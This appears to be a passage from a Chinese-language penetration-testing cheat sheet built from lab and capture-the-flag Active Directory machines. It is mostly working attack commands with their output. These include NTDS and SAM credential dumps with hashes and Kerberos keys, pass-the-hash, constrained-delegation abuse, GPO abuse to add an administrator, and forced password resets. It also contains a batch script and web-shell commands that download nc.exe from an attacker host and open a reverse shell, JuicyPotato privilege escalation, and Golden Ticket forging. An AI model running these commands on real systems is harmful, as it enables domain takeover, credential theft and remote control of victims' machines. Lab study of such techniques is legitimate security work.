 0030   B8 DD 0C E7 35 0E 1D 37  18 AA CA BD D6 C7 90 26   ....5..7.......&
NL$KM:48e8edc09fc8d4be3781d72bd4b187c13ca7da683bcf48df9c246488d4838bf0cecaf8fb07c8070a4a5af6ad11db8728b8dd0ce7350e1d3718aacabdd6c79026
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:bbabdc192282668fe5190ab0c5150b34:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:34d77123d1c64e2da30028f21bbb91d0:::
MrRobot:1104:aad3b435b51404eeaad3b435b51404ee:c8fa8686516464c51cfc0bdc3e52ef9e:::
DC$:1000:aad3b435b51404eeaad3b435b51404ee:59895085a4120299fc9fb7158c5b310d:::
EVILPC$:2101:aad3b435b51404eeaad3b435b51404ee:2ce986df7478744a81b7d00446da7417:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:0218bc05d978eff9d49b5578b0b82d2b6f6fd19b47b55f91c07a555dac208574
Administrator:aes128-cts-hmac-sha1-96:4f3a074e29171c06ab3db041c1be2128
Administrator:des-cbc-md5:34701ccb6efb9704
krbtgt:aes256-cts-hmac-sha1-96:1767397277e40d45c7924647e4b2ce3b211a87bbe5aa345beba0cb95886d696f
krbtgt:aes128-cts-hmac-sha1-96:ab93922b57ce1a5ab5e6e8f4ea078f4e
krbtgt:des-cbc-md5:58a104e55ec89eb9
MrRobot:aes256-cts-hmac-sha1-96:7cd49c483c6f0e1977b9d0939c84f72d017724c26bb54d742309e70f0872a1d5
MrRobot:aes128-cts-hmac-sha1-96:67d90694c72b439b2921976fb1f775cf
MrRobot:des-cbc-md5:62b39b86f862d3fd
DC$:aes256-cts-hmac-sha1-96:c8f24757655c70f50c7ec4fdaa365848392a2a969b4da2c0e3fc4580290bd234
DC$:aes128-cts-hmac-sha1-96:f273380db059a96f5f66ea2cfdce97b0
DC$:des-cbc-md5:34ae2a0d1cd9ecdc
EVILPC$:aes256-cts-hmac-sha1-96:12bf6710bb192fe177171749e5a228cb0940b783561f2a88558e5adbe0b25b1a
EVILPC$:aes128-cts-hmac-sha1-96:1fc6a16715a142b4fb8a38b230bcf6d5
EVILPC$:des-cbc-md5:57ec67611675d089
[*] Cleaning up...
[*] Stopping service RemoteRegistry
[-] SCMR SessionError: code: 0x41b - ERROR_DEPENDENT_SERVICES_RUNNING - A stop control has been sent to a service that other running services are dependent on.
[*] Cleaning up...
[*] Stopping service RemoteRegistry
Exception ignored in: <function Registry.__del__ at 0x7f06f7e08900>
Traceback (most recent call last):
  File "/usr/lib/python3/dist-packages/impacket/winregistry.py", line 172, in __del__
  File "/usr/lib/python3/dist-packages/impacket/winregistry.py", line 169, in close
  File "/usr/lib/python3/dist-packages/impacket/examples/secretsdump.py", line 409, in close
  File "/usr/lib/python3/dist-packages/impacket/smbconnection.py", line 633, in closeFile
  File "/usr/lib/python3/dist-packages/impacket/smb3.py", line 1357, in close
  File "/usr/lib/python3/dist-packages/impacket/smb3.py", line 474, in sendSMB
  File "/usr/lib/python3/dist-packages/impacket/smb3.py", line 443, in signSMB
  File "/usr/lib/python3/dist-packages/impacket/crypto.py", line 150, in AES_CMAC
  File "/usr/lib/python3/dist-packages/Cryptodome/Cipher/AES.py", line 228, in new
KeyError: 'Cryptodome.Cipher.AES'
Exception ignored in: <function Registry.__del__ at 0x7f06f7e08900>
Traceback (most recent call last):
  File "/usr/lib/python3/dist-packages/impacket/winregistry.py", line 172, in __del__
  File "/usr/lib/python3/dist-packages/impacket/winregistry.py", line 169, in close
  File "/usr/lib/python3/dist-packages/impacket/examples/secretsdump.py", line 409, in close
  File "/usr/lib/python3/dist-packages/impacket/smbconnection.py", line 633, in closeFile
  File "/usr/lib/python3/dist-packages/impacket/smb3.py", line 1357, in close
  File "/usr/lib/python3/dist-packages/impacket/smb3.py", line 474, in sendSMB
  File "/usr/lib/python3/dist-packages/impacket/smb3.py", line 443, in signSMB
  File "/usr/lib/python3/dist-packages/impacket/crypto.py", line 150, in AES_CMAC
  File "/usr/lib/python3/dist-packages/Cryptodome/Cipher/AES.py", line 228, in new
KeyError: 'Cryptodome.Cipher.AES'
```

```smali
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# nxc smb 192.168.21.130 -u administrator -H bbabdc192282668fe5190ab0c5150b34
SMB         192.168.21.130  445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:novice.com) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         192.168.21.130  445    DC               [+] novice.com\administrator:bbabdc192282668fe5190ab0c5150b34 (Pwn3d!)

┌──(root㉿kaada)-[/home/kali/Desktop]
└─# impacket-wmiexec -k -no-pass DC.novice.com
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>whoami
novice\administrator
```

## 针对 Domain Controller 的约束委派攻击

为了伪造域管（Administrator）去访问 DC 的 C$ 共享 ，攻击需要利用 Kerberos 协议的两个关键扩展协议：**S4U2Self** (Service for User to Self) 和 **S4U2Proxy** (Service for User to Proxy)。

- **前置条件：获取机器账户凭证**

  **操作**:使用 Mimikatz 从 172.22.2.16 的内存中导出了机器账户 `MSSQLSERVER$` 的 NTLM Hash (`f496fe749b403f432a5e2c0d49113a29`) 。

  - **原理**：只有拥有该服务（机器）账户的凭证，才能以该服务的身份向 KDC（密钥分发中心）发起委派请求。
- **第一步：申请机器账户的 TGT**

  **操作**：执行 `Rubeus.exe asktgt /user:MSSQLSERVER$ /rc4:f496...` 。

  **原理**：利用刚拿到的 NTLM Hash（RC4 加密），向域控伪造正常的 AS-REQ 请求，换取 `MSSQLSERVER$` 这个机器账户的 TGT（票据授权票据） 。
- **第二步：S4U2Self (服务代表用户向自己申请票据)**

  **操作**：包含在 `Rubeus.exe s4u /impersonateuser:Administrator ...` 命令的底层执行中

  **原理**：`MSSQLSERVER$` 拿着自己的 TGT 告诉 KDC：“域管 Administrator 正在访问我，请给我一张 Administrator 访问我自己的 TGS（服务票据）”。由于 S4U2Self 的特性，KDC **不需要验证 Administrator 的密码**，直接返回一张以 Administrator 身份访问 `MSSQLSERVER$` 的 TGS。且此票据带有 `forwardable`（可转发）属性 。
- **第三步：S4U2Proxy (代表用户向其他服务申请票据)**

  **操作**：请求指定服务 `/msdsspn:CIFS/DC.xiaorang.lab /ptt` 。

  **原理**：`MSSQLSERVER$` 再次联系 KDC ：“我现在要代表 Administrator 去访问域控的 `CIFS` 服务（文件共享），这是刚刚你给我的、带有可转发属性的 Administrator 的 TGS”。KDC 检查 Active Directory 属性，发现 `MSSQLSERVER$` 确实被配置了到 `CIFS/DC.xiaorang.lab` 的约束委派权限 。验证通过，KDC 生成一张 Administrator 访问域控 CIFS 的最终 TGS，发给 `MSSQLSERVER$`。
- **第四步：凭证注入与利用**

  **操作**：Rubeus的 `/ptt` (Pass-The-Ticket) 参数直接将最后获取的高权限 TGS 注入到当前内存会话中

  **原理**：此时当前系统的上下文已经拥有了域管访问 DC 共享目录的合法票据，因此可以直接通过 `dir \\DC.xiaorang.lab\c$` 列出并读取 `flag04.txt` ，完成对整个域环境的最终攻陷。

  ## SID History 属性滥用

  > SID（安全标识符）是 Windows 系统中用于标识用户、组和计算机的唯一 ID。`SIDHistory` 属性的初衷是为了支持域迁移：当一个账号从 A 域迁移到 B 域时，系统会把该账号在 A 域的旧 SID 保存到新账号的 `SIDHistory` 属性中，这样用户就能无缝访问 A 域的原有资源。 **漏洞产生于滥用**：如果在同一个域内，攻击者能够将一个高权限组（如 Domain Admins，其 SID 结尾通常为 `512`）的 SID 写入到一个普通用户的 `SIDHistory` 属性中，那么当该普通用户登录时，其生成的访问令牌（Token）就会包含高权限组的 SID，从而直接“继承”了域管权限。

## 组员对核心组策略（DEFAULT DOMAIN POLICY）拥有GenericWrite权限

将自己添加进管理员组中

```prolog
*Evil-WinRM* PS C:\Users\TEMP\Documents> .\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount charlotte --GPOName "Default Domain Policy"
[+] Domain = secura.yzx
[+] Domain Controller = dc01.secura.yzx
[+] Distinguished Name = CN=Policies,CN=System,DC=secura,DC=yzx
[+] SID Value of charlotte = S-1-5-21-3453094141-4163309614-2941200192-1104
[+] GUID of "Default Domain Policy" is: {31B2F340-016D-11D2-945F-00C04FB984F9}
[+] File exists: \\secura.yzx\SysVol\secura.yzx\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf
[+] The GPO does not specify any group memberships.
[+] versionNumber attribute changed successfully
[+] The version number in GPT.ini was increased successfully.
[+] The GPO was modified to include a new local admin. Wait for the GPO refresh cycle.
[+] Done!
强制更新组策略
*Evil-WinRM* PS C:\Users\TEMP\Documents> gpupdate /force
Updating policy...
Computer Policy update has completed successfully.
User Policy update has completed successfully.
```

```crmsh
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# evil-winrm -i 192.168.228.97  -u charlotte -p 'Game2On4.!'

Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\TEMP\Documents> whoami /groups

GROUP INFORMATION
-----------------

Group Name                                 Type             SID          Attributes
========================================== ================ ============ ===============================================================
Everyone                                   Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators                     Alias            S-1-5-32-544 Mandatory group, Enabled by default, Enabled group, Group owner
BUILTIN\Remote Management Users            Alias            S-1-5-32-580 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access Alias            S-1-5-32-554 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                       Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication           Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level       Label            S-1-16-12288
```

## 远程下载nc.exe然后反弹shell

```swift
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# cat shell.bat
powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "iwr -Uri 'http://192.168.45.246/nc.exe' -OutFile 'c:\windows\temp\nc.exe'; c:\windows\temp\nc.exe -e cmd.exe 192.168.45.246 4444"

┌─[root@htb-czuyfeonkj]─[/home/skyarrow/Desktop]
└──╼ #curl "http://10.129.25.107:8080/upload/85c7e2c0-d9c7-40e1-a214-678558affffb.php" -H 'cmd: powershell -c "iwr -uri http://10.10.14.91:8000/nc.exe -outfile C:\Windows\Temp\nc.exe"'
	PNG
┌─[✗]─[root@htb-czuyfeonkj]─[/home/skyarrow/Desktop]
└──╼ #curl "http://10.129.25.107:8080/upload/85c7e2c0-d9c7-40e1-a214-678558affffb.php" -H "cmd: start C:\Windows\Temp\nc.exe -e cmd.exe 10.10.14.91 4444"
```

## smb共享传输文件

攻击机启动smb服务：

```bash
sudo impacket-smbserver share $(pwd) -smb2support
```

靶机复制文件过去：

```nginx
copy CEH.kdbx \\10.10.14.69\share\
```

## 显示隐藏文件

```apache
c:\Users\Administrator\Desktop> dir /r
 Volume in drive C has no label.
 Volume Serial Number is 71A1-6FA1

 Directory of c:\Users\Administrator\Desktop

11/08/2017  10:05 AM    <DIR>          .
11/08/2017  10:05 AM    <DIR>          ..
12/24/2017  03:51 AM                36 hm.txt
                                    34 hm.txt:root.txt:$DATA
11/08/2017  10:05 AM               797 Windows 10 Update Assistant.lnk
               2 File(s)            833 bytes
               2 Dir(s)   2,662,121,472 bytes free
```

## 读取备用数据流（Alternate Data Streams, ADS）

```llvm
c:\Users\Administrator\Desktop> more < hm.txt:root.txt
afbc5bd4b615a60648cec41c6ac92530

c:\Users\Administrator\Desktop> powershell -c "Get-Content -Path hm.txt -Stream root.txt"
afbc5bd4b615a60648cec41c6ac92530
```

## rid爆破输出到用户名

```routeros
┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ nxc smb 192.168.205.146 -u charlie -p charlie --rid-brute|awk -F '\' '{print $2}'|awk '{print $1}' > user

密码喷洒结合
┌─[root@htb-qu8ghwz3ok]─[/home/skyarrow/Desktop]
└──╼ #nxc smb 10.129.96.157 -u 'Hazard' -p 'stealth1agent' --rid-brute
SMB         10.129.96.157   445    SUPPORTDESK      [*] Windows 10 / Server 2019 Build 17763 x64 (name:SUPPORTDESK) (domain:SupportDesk) (signing:False) (SMBv1:None)
SMB         10.129.96.157   445    SUPPORTDESK      [+] SupportDesk\Hazard:stealth1agent
SMB         10.129.96.157   445    SUPPORTDESK      500: SUPPORTDESK\Administrator (SidTypeUser)
SMB         10.129.96.157   445    SUPPORTDESK      501: SUPPORTDESK\Guest (SidTypeUser)
SMB         10.129.96.157   445    SUPPORTDESK      503: SUPPORTDESK\DefaultAccount (SidTypeUser)
SMB         10.129.96.157   445    SUPPORTDESK      504: SUPPORTDESK\WDAGUtilityAccount (SidTypeUser)
SMB         10.129.96.157   445    SUPPORTDESK      513: SUPPORTDESK\None (SidTypeGroup)
SMB         10.129.96.157   445    SUPPORTDESK      1008: SUPPORTDESK\Hazard (SidTypeUser)
SMB         10.129.96.157   445    SUPPORTDESK      1009: SUPPORTDESK\support (SidTypeUser)
SMB         10.129.96.157   445    SUPPORTDESK      1012: SUPPORTDESK\Chase (SidTypeUser)
SMB         10.129.96.157   445    SUPPORTDESK      1013: SUPPORTDESK\Jason (SidTypeUser)
┌─[root@htb-qu8ghwz3ok]─[/home/skyarrow/Desktop]
└──╼ #vim rid-username.txt
┌─[root@htb-qu8ghwz3ok]─[/home/skyarrow/Desktop]
└──╼ #vim password.txt
┌─[root@htb-qu8ghwz3ok]─[/home/skyarrow/Desktop]
└──╼ #nxc smb 10.129.96.157 -u rid-username.txt -p password.txt
SMB         10.129.96.157   445    SUPPORTDESK      [*] Windows 10 / Server 2019 Build 17763 x64 (name:SUPPORTDESK) (domain:SupportDesk) (signing:False) (SMBv1:None)
SMB         10.129.96.157   445    SUPPORTDESK      [-] SupportDesk\Administrator:$uperP@ssword STATUS_LOGON_FAILURE
SMB         10.129.96.157   445    SUPPORTDESK      [-] SupportDesk\Hazard:$uperP@ssword STATUS_LOGON_FAILURE
SMB         10.129.96.157   445    SUPPORTDESK      [-] SupportDesk\support:$uperP@ssword STATUS_LOGON_FAILURE
SMB         10.129.96.157   445    SUPPORTDESK      [-] SupportDesk\Chase:$uperP@ssword STATUS_LOGON_FAILURE
SMB         10.129.96.157   445    SUPPORTDESK      [-] SupportDesk\Jason:$uperP@ssword STATUS_LOGON_FAILURE
SMB         10.129.96.157   445    SUPPORTDESK      [-] SupportDesk\:$uperP@ssword STATUS_LOGON_FAILURE
SMB         10.129.96.157   445    SUPPORTDESK      [-] SupportDesk\:$uperP@ssword STATUS_LOGON_FAILURE
SMB         10.129.96.157   445    SUPPORTDESK      [-] SupportDesk\Administrator:Q4)sJu\Y8qz*A3?d STATUS_LOGON_FAILURE
SMB         10.129.96.157   445    SUPPORTDESK      [-] SupportDesk\Hazard:Q4)sJu\Y8qz*A3?d STATUS_LOGON_FAILURE
SMB         10.129.96.157   445    SUPPORTDESK      [-] SupportDesk\support:Q4)sJu\Y8qz*A3?d STATUS_LOGON_FAILURE
SMB         10.129.96.157   445    SUPPORTDESK      [+] SupportDesk\Chase:Q4)sJu\Y8qz*A3?d
```

## ldapdomaindump信息搜集

```nginx
ldapdomaindump -u 'SOUPEDECODE.LOCAL\zximena448' -p 'internet' 192.168.56.126
```

## SAM转储

```smali
┌──(root㉿kaada)-[/tmp]
└─# impacket-smbserver -smb2support kali ./share
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

设置 SMB 服务器后，我们利用impacket-reg 工具远程备份SAM注册表项。
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# impacket-reg -dc-ip 192.168.56.126 SOUPEDECODE.LOCAL/zximena448:internet@192.168.56.126 backup -o '\\192.168.56.104\kali'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[!] Cannot check RemoteRegistry status. Triggering start trough named pipe...
[*] Saved HKLM\SAM to \\192.168.56.104\kali\SAM.save
[*] Saved HKLM\SYSTEM to \\192.168.56.104\kali\SYSTEM.save
[*] Saved HKLM\SECURITY to \\192.168.56.104\kali\SECURITY.save

```

## 使用impacket-secretsdump 转储SAM备份的内容

```tap
┌──(root㉿kaada)-[/tmp/share]
└─# impacket-secretsdump -sam SAM.save  -system SYSTEM.save -security SECURITY.save LOCAL
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Target system bootKey: 0x0c7ad5e1334e081c4dfecd5d77cc2fc6
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:209c6174da490caeb422f3fa5a7ae634:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC
$MACHINE.ACC:plain_password_hex:b9f767678dad56091573320bd96c5d7d286124de5d63001258afaf1d57a88983f5136bc76f8aac02bd7b6499374b5eb54cfa57976d0d2b3f2039f758370f31f24995593cc226f2dbedddb9606601717dbb36d0a591d343c7737bdfa0f701cdc443003ca379aadcb3f9298b084efaa2901839eb1df151695fbd90b64e087971e9c94995e606496feb2691b4830a1a3964ed17c81f19ed3ba8ec60e9eafc328b243071549ed24f39618ba3ab7797bcc689273044ecfc72663c43298c0974c7d4905f24fcb1d7d4ed64d4c8cdd832cb730d2b50fb7d179971d601d0fbb1fa94fa7258076bd382a98ae0b3aca84ebdcb7aa2
$MACHINE.ACC: aad3b435b51404eeaad3b435b51404ee:483ff89fd010b2f4fcf2b0f6be6989da
[*] DPAPI_SYSTEM
dpapi_machinekey:0x829d1c0e3b8fdffdc9c86535eac96158d8841cf4
dpapi_userkey:0x4813ee82e68a3bf9fec7813e867b42628ccd9503
[*] NL$KM
 0000   44 C5 ED CE F5 0E BF 0C  15 63 8B 8D 2F A3 06 8F   D........c../...
 0010   62 4D CA D9 55 20 44 41  75 55 3E 85 82 06 21 14   bM..U DAuU>...!.
 0020   8E FA A1 77 0A 9C 0D A4  9A 96 44 7C FC 89 63 91   ...w......D|..c.
 0030   69 02 53 95 1F ED 0E 77  B5 24 17 BE 6E 80 A9 91   i.S....w.$..n...
NL$KM:44c5edcef50ebf0c15638b8d2fa3068f624dcad95520444175553e85820621148efaa1770a9c0da49a96447cfc896391690253951fed0e77b52417be6e80a991
[*] Cleaning up...
```

## 用机器账户进行dsync

```ruby
┌──(root㉿kaada)-[/tmp/share]
└─# impacket-secretsdump -hashes :483ff89fd010b2f4fcf2b0f6be6989da 'SOUPEDECODE.LOCAL/DC01$@192.168.56.126' -just-dc-user Administrator
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:8982babd4da89d33210779a6c5b078bd:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:01dc1e0f079f2dfe4a880156b7192acc658b8733cc87f1c5be32c291ad8e0318
Administrator:aes128-cts-hmac-sha1-96:4b4cf4064e92346339b1a3ef3ff65d6b
Administrator:des-cbc-md5:b0614357f8160ef4
[*] Cleaning up...
```

## ldapdomaindump收集域信息

```bash
# 建个文件夹存放结果
mkdir domain_info && cd domain_info

# 执行 LDAP Dump
ldapdomaindump ldap://192.168.56.126 -u 'SOUPEDECODE.LOCAL\xkate578' -p 'jesuschrist'
```

## 把自己加进远程管理组

```gradle
┌──(root㉿kaada)-[/home/kali/Desktop/domain_info]
└─# net rpc group addmem "Remote Management Users" "xkate578" -U "xkate578%jesuschrist" -S 192.168.56.126

```

## rpc/bloodyad/impacket-changepasswd远程改密码

```awk
┌──(kali㉿kali)-[~/temp/DC03/domain]
└─$ rpcclient -U "xkate578" $IP
Password for [WORKGROUP\xkate578]:
rpcclient $> setuserinfo2 fbeth103 23 hgbe02pass
# setuserinfo2是rpcclient中的一个命令，用于修改用户账户的信息
# 23：表示要修改的属性类型（RID，即安全标识符的后缀）。在 Windows 中，23 对应用户密码属性。
rpcclient $> exit
```

```stylus
┌──(kali㉿kali)-[~/temp/DC03/domain]
└─$ bloodyAD -d SUPEDECDE.LCAL --host $IP -u xkate578 -p jesuschrist set password fbeth103 hgbe02pass
[+] Password changed successfully!
```

```pgsql
┌──(kali㉿kali)-[~/temp/DC03/domain]
└─$ impacket-changepasswd 'soupedecode/fbeth103'@$IP -altuser xkate578 -altpass jesuschrist -newpass hgbe02pass -no-pass -reset
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Setting the password of soupedecode\fbeth103 as soupedecode\xkate578
[*] Connecting to DCE/RPC as soupedecode\xkate578
[*] Password was changed successfully.
[!] User no longer has valid AES keys for Kerberos, until they change their password again.
```

## Juicypotato

```mipsasm
为了百分之百绕过这种命令行引号转义和解析问题，最稳妥的方法是把反弹 Shell 的命令写进一个 .bat 批处理文件中，然后让 JuicyPotato 直接去执行这个文件。

修复步骤
第一步：在靶机上生成批处理文件
在 Web Shell 的命令框中执行以下命令，将 nc 弹 Shell 的指令写入 rev.bat：

DOS
echo C:\Windows\Temp\nc.exe 192.168.56.104 5555 -e cmd.exe > C:\Windows\Temp\rev.bat
你可以执行 type C:\Windows\Temp\rev.bat 检查一下里面的内容是否正确。

第二步：让 JuicyPotato 执行批处理文件
由于所有的参数都写在 .bat 里了，现在调用 JuicyPotato 就不需要再加 -a 参数了。在 Web Shell 中执行：

DOS
C:\Windows\Temp\JuicyPotato.exe -l 1337 -p C:\Windows\Temp\rev.bat -t *
第三步：在 Kali 接收 SYSTEM Shell
切回你的 Kali 监听窗口 (nc -lvvp 5555)。一旦 .bat 被成功触发，你就会获得一个 nt authority\system 权限的 Shell。

(💡 补充提示：JuicyPotato 默认使用 BITS 服务的 CLSID。极少部分情况下，如果上述命令执行后显示 Testing {4991d34b...} ... FAILED，说明默认的 CLSID 在这台 Win7 上不可用。你可以加上 -c {F3130C68-B739-4815-9926-FA8986B7E20E} 或其他 Win7 专属 CLSID 再次尝试。)
```

## bloodyad/ Impacket 修改密码

```pgsql
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# nxc smb 192.168.56.126 -u rtina979 -p 'Z~l3JhcV#7Q-1#M'
SMB         192.168.56.126  445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:None)
SMB         192.168.56.126  445    DC01             [-] SOUPEDECODE.LOCAL\rtina979:Z~l3JhcV#7Q-1#M STATUS_PASSWORD_EXPIRED

bloodyAD -d SOUPEDECODE.LOCAL -u rtina979 -p 'Z~l3JhcV#7Q-1#M' --host 192.168.56.126 set password rtina979 'Hacker123!@#456'

impacket-smbpasswd SOUPEDECODE.LOCAL/rtina979:'Z~l3JhcV#7Q-1#M'@192.168.56.126 -newpass 'Hacker123!@#456'
```

## 密码过期的最终修改方案

```autoit
cat <<EOF > krb5_temp.conf
[libdefaults]
    default_realm = SOUPEDECODE.LOCAL
[realms]
    SOUPEDECODE.LOCAL = {
        kdc = 192.168.56.126
        admin_server = 192.168.56.126
        kpasswd_server = 192.168.56.126
    }
EOF

KRB5_CONFIG=krb5_temp.conf kinit rtina979@SOUPEDECODE.LOCAL
按下回车后，见证奇迹的时刻到了：

它会提示 Password for rtina979@SOUPEDECODE.LOCAL:（粘贴你的旧密码 Z~l3JhcV#7Q-1#M）

紧接着，Kerberos 服务器会直接拦截你，并提示类似 Password expired. You must change it now.

按照提示输入两次你的新密码（比如 Hacker@2026Server）。

只要终端没有报错返回，就说明密码已经通过 Kerberos 通道硬改成功了！

最后，带上你的新密码，去接收你的战利品吧：
```

### 拥有krbtgt哈希后制作黄金票据的方法

```prolog
拿到 krbtgt 用户的 NTLM Hash，意味着你已经达成了内网渗透的终极目标——彻底掌控整个域 (Domain Compromise)！

krbtgt 是域控用来加密所有 Kerberos 票据授予票据 (TGT) 的账号。拥有了它的 Hash，你就可以伪造域内任何用户（包括 Domain Admin）的凭证，这就是大名鼎鼎的黄金票据 (Golden Ticket)。

制作黄金票据，你需要集齐 4 个核心要素。你现在已经有了 3 个：

krbtgt NTLM Hash: 0f55cdc40bd8f5814587f7e6b2f85e6f

域名 (Domain FQDN): SOUPEDECODE.LOCAL

要伪造的用户名: 通常我们伪造 Administrator

域 SID (Domain SID): 唯一缺失的一环。

第一步：获取域 SID (Domain SID)
域 SID 是域的唯一标识符。既然你之前已经通过 rtina979 账号修改了密码并能访问 SMB，你可以直接向域控查询这个 SID。

在 Kali 中使用 Impacket 的 lookupsid.py：

Bash
impacket-lookupsid SOUPEDECODE.LOCAL/rtina979:'Hacker@2026Server'@192.168.56.126
在输出的顶部，你会看到类似这样的信息：
Domain SID is: S-1-5-21-XXXXXXXXX-YYYYYYYYY-ZZZZZZZZZ
(把这一整串记录下来，不要带最后的具体用户 RID，只需到最后一个破折号前的数字)

第二步：伪造黄金票据 (Golden Ticket)
有了 SID 后，我们使用 Impacket 的 ticketer.py 来伪造票据。它会在你的当前目录下生成一个 .ccache 格式的票据文件。

执行以下命令（将其中的 <你的Domain_SID> 替换为上一步获取的真实 SID）：

Bash
impacket-ticketer -nthash 0f55cdc40bd8f5814587f7e6b2f85e6f -domain-sid <你的Domain_SID> -domain SOUPEDECODE.LOCAL Administrator
如果成功，终端会提示 [+] Ticket successfully created and saved as Administrator.ccache。

第三步：注入票据并执行最高权限命令 (Pass-The-Ticket)
票据生成后，你需要把它导入到当前终端的环境变量中，让其他 Impacket 工具知道它的存在：

Bash
export KRB5CCNAME=Administrator.ccache
最后一步：王者降临！
由于 Kerberos 认证极其依赖主机名解析，你不能使用 IP 地址，必须使用域控的机器名（你之前的扫描显示机器名为 DC01）。
确保你的 /etc/hosts 文件中有 192.168.56.126 DC01.SOUPEDECODE.LOCAL DC01。

然后，使用票据直接弹回一个系统最高权限的 Shell：

Bash
impacket-psexec -k -no-pass DC01.SOUPEDECODE.LOCAL
(参数解析：-k 代表使用 Kerberos 票据认证，-no-pass 代表不使用密码)

进去之后，执行 whoami，享受看着 nt authority\system 打印在屏幕上的快感吧！
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# echo "192.168.56.126 DC01.SOUPEDECODE.LOCAL DC01 SOUPEDECODE.LOCAL" >> /etc/hosts

┌──(root㉿kaada)-[/home/kali/Desktop]
└─# impacket-ticketer -nthash 0f55cdc40bd8f5814587f7e6b2f85e6f -domain-sid S-1-5-21-2986980474-46765180-2505414164 -domain SOUPEDECODE.LOCAL Administrator
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Creating basic skeleton ticket and PAC Infos
[*] Customizing ticket for SOUPEDECODE.LOCAL/Administrator
[*]     PAC_LOGON_INFO
[*]     PAC_CLIENT_INFO_TYPE
[*]     EncTicketPart
[*]     EncAsRepPart
[*] Signing/Encrypting final ticket
[*]     PAC_SERVER_CHECKSUM
[*]     PAC_PRIVSVR_CHECKSUM
[*]     EncTicketPart
[*]     EncASRepPart
[*] Saving ticket in Administrator.ccache

┌──(root㉿kaada)-[/home/kali/Desktop]
└─# impacket-psexec -k -no-pass DC01.SOUPEDECODE.LOCAL
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[-] Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)

┌──(root㉿kaada)-[/home/kali/Desktop]
└─# sudo ntpdate 192.168.56.126
2026-05-17 16:59:14.543672 (+0000) +57405.778097 +/- 0.000679 192.168.56.126 s1 no-leap
CLOCK: time stepped by 57405.778097

┌──(root㉿kaada)-[/home/kali/Desktop]
└─# impacket-psexec -k -no-pass DC01.SOUPEDECODE.LOCAL
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Requesting shares on DC01.SOUPEDECODE.LOCAL.....
[*] Found writable share ADMIN$
[*] Uploading file XoemhmDL.exe
[*] Opening SVCManager on DC01.SOUPEDECODE.LOCAL.....
[*] Creating service Maxp on DC01.SOUPEDECODE.LOCAL.....
[*] Starting service Maxp.....

注意域名和sid
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# impacket-ticketer -nthash 0f55cdc40bd8f5814587f7e6b2f85e6f -domain-sid S-1-5-21-2986980474-46765180-2505414164 -domain SOUPEDECODE.LOCAL Administrator
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Creating basic skeleton ticket and PAC Infos
[*] Customizing ticket for SOUPEDECODE.LOCAL/Administrator
[*]     PAC_LOGON_INFO
[*]     PAC_CLIENT_INFO_TYPE
[*]     EncTicketPart
[*]     EncAsRepPart
[*] Signing/Encrypting final ticket
